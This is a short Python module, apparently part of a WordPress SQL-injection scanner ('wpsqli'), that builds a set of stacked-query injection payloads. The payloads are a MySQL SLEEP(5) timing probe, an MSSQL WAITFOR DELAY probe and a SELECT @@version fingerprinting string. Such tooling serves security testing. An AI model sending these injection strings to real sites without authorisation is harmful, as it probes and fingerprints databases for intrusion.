"""Stacked-query payloads. Rare in MySQL/WP but tested for completeness."""
from wpsqli.payloads.base import BasePayloadFactory, Payload, PayloadSet


class StackedPayloads(BasePayloadFactory):
    technique = "stacked"

    def build(self, **_):
        ps = PayloadSet(technique="stacked")
        templates = [
            "'; SELECT SLEEP(5)-- -",
            "'; WAITFOR DELAY '0:0:5'-- -",  # MSSQL fallback
            "'; SELECT @@version-- -",
        ]
        for t in templates:
            ps.items.append(Payload(raw=t, technique="stacked", description="Stacked query probe"))
        return ps
